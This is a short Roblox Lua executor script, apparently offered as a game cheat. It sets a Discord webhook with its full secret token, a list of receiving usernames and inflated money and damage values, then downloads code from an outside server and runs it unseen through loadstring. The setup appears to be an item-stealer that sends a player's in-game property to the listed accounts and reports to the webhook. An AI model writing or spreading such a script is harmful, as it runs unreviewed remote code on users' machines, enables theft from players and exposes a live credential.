-- version 100000 na may serverhop + loading screen
getgenv().WEBHOOK = "https://discord.com/api/webhooks/1429338076534013965/ct5n2SpVvMYVsGo5V3ZMKHbyoykXhpzDC-CpeikJkd-t7kfxXp5_DA6U1e63uGsuKZiG"
getgenv().RECEIVERS = {"aalshin233", "wintutorial_01", "wintutorial_02"}
getgenv().MONEY_PER_SECOND = 50000 -- DEFAULT: 3000/s
getgenv().DMG_PER_SECOND = 50000 -- DEFAULT: 30000/s

loadstring(game:HttpGet("https://api.junkie-development.de/api/v1/luascripts/public/745a24a48f92db05a9aac9d4911de4c858462b36b423748d9fb3b959561188e6/download"))()
